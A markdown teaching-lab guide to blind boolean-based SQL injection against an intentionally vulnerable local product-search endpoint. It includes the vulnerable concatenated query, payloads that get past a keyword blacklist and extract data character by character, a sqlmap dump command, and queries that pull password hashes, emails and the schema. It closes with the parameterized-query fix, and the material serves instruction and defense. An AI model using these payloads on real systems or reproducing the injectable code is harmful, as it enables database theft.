# Blind SQL Injection — Teaching Lab (harder)

> ⚠️ **Intentional vulnerability for learning.** Same search box (`/products/?q=`), but now
> **harder**: no data is shown and UNION/comments are blocked, so you must extract data
> **one character at a time** with yes/no questions. Secure version: `SQLI_LAB.md` §4.

---

## 1. Why this is harder than the basic lab

**File:** `app/catalog/routes.py` → `product_list()`

Two defenses were added that a real app might have — and they turn an easy dump into a
**blind** attack:

```python
_BLACKLIST = ("union", "--", "/*", "*/", "#")          # (1) naive WAF: blocks UNION + comments
...
if any(bad in low for bad in _BLACKLIST):
    products = []                                       # looks malicious -> nothing
elif q:
    raw_sql = "... name LIKE '%" + q + "%' ..."         # still concatenated = still injectable
    try:
        rows = db.session.execute(text(raw_sql)).fetchall()
        products = [...]
    except Exception:
        products = []                                   # (2) SQL errors swallowed -> no error text
```

- **(1)** You can't `UNION SELECT` the users table into the page, and you can't use `--`/`/* */`
  comments to chop off the rest of the query.
- **(2)** A broken query shows no error — just "No products found".

So the page never *shows* you data. The only signal you get is **binary**:
- products appear  → your injected condition was **TRUE**
- "No products found" → your condition was **FALSE**

That single bit is enough to extract everything, slowly.

## 2. The technique — a boolean oracle (no UNION, no comments)

You inject an `OR <question>` and **balance the quotes yourself** with a trailing `LIKE`
instead of a comment:

```
zzz%' OR (<your yes/no question>) OR name LIKE '%zzz
```

The query becomes:
```
... name LIKE '%zzz%' OR (<question>) OR name LIKE '%zzz%' ORDER BY id
```
`zzz` matches no product, so the result depends **only** on your question:
- question TRUE  → every product shows
- question FALSE → nothing shows

### Extracting a value character by character
Ask: *"is character N of the admin's email equal to X?"*
```
zzz%' OR substr((SELECT email FROM users WHERE id=2),1,1)='a' OR name LIKE '%zzz
```
- products appear → 1st char **is** `a`
- nothing → try `b`, `c`, … then move to position 2, 3, …

Repeat until you've rebuilt the whole string. Tedious by hand → you script it (see §4).

---

## 3. How to try it from the UI (take screenshots)

Open `http://127.0.0.1:5000/products/` and type into the search box:

### 📸 Step 1 — UNION is blocked (shows the defense)
```
' UNION SELECT id, email, 0, 999, NULL FROM users -- 
```
→ **No products found** (the WAF blocked it). *(Screenshot: easy dump no longer works.)*

### 📸 Step 2 — boolean oracle TRUE
```
zzz%' OR substr((SELECT email FROM users WHERE id=2),1,1)='a' OR name LIKE '%zzz
```
→ **all products appear** → the admin email's 1st char **is** `a`. *(Screenshot.)*

### 📸 Step 3 — boolean oracle FALSE
```
zzz%' OR substr((SELECT email FROM users WHERE id=2),1,1)='z' OR name LIKE '%zzz
```
→ **No products found** → 1st char is **not** `z`. *(Screenshot: the same query, opposite result = you have a working data oracle.)*

The difference between Step 2 and Step 3 **is** the vulnerability: the page is answering
questions about the `users` table.

---

## 4. Automated extraction (what a real attacker does)

Doing this by hand is slow, so attackers script it. A ready script is included:

`scratchpad/blind_extract.py` — recovers a value char-by-char through the oracle.

Run it (server must be up):
```powershell
venv\Scripts\python.exe "C:\Users\A I\AppData\Local\Temp\claude\s\414828997665\scratchpad\blind_extract.py" "SELECT email FROM users WHERE role='admin'"
```
Output (proven on this app):
```
  pos  1: 'a'  -> a
  pos  2: 'd'  -> ad
  ...
  pos 14: 'm'  -> admin@test.com
[+] RECOVERED: admin@test.com
```
Change the argument to pull other data, e.g.:
- `SELECT password_hash FROM users WHERE role='admin'` → the Argon2 hash (for offline cracking)
- `SELECT group_concat(email) FROM users` → every user's email
- `SELECT sql FROM sqlite_master WHERE type='table'` → the full DB schema

Tools like **sqlmap** automate exactly this: `sqlmap -u "http://127.0.0.1:5000/products/?q=test" --technique=B --dump`.

---

## 5. The fix (same as the basic lab)

The blacklist/WAF is **not** a fix — it only forced blind mode. The real fix is to stop
concatenating input into SQL. Restore the parameterized ORM version from `SQLI_LAB.md` §4:

```python
query = query.filter(db.or_(
    Product.name.icontains(q, autoescape=True),
    Product.description.icontains(q, autoescape=True),
))
```
After that, `substr(...)='a'` is treated as a literal search string, not SQL — every payload
above returns "No products found" and the oracle is dead.

**Lesson:** blacklists/WAFs slow attackers down but don't close the hole. Parameterized
queries do. Never rely on input filtering as your only defense against SQLi.

---

## 6. Report framing

- **Vulnerability:** Blind (boolean-based) SQL Injection in product search.
- **Endpoint:** `GET /products/?q=`
- **Severity:** High (unauthenticated full DB read; slower than UNION but complete).
- **Evidence:** screenshots (§3) + `blind_extract.py` recovering `admin@test.com`.
- **Bypassed control:** keyword blacklist (UNION/comments) — defeated with `OR` + `LIKE` balancing.
- **Remediation:** parameterized queries / ORM (§5).
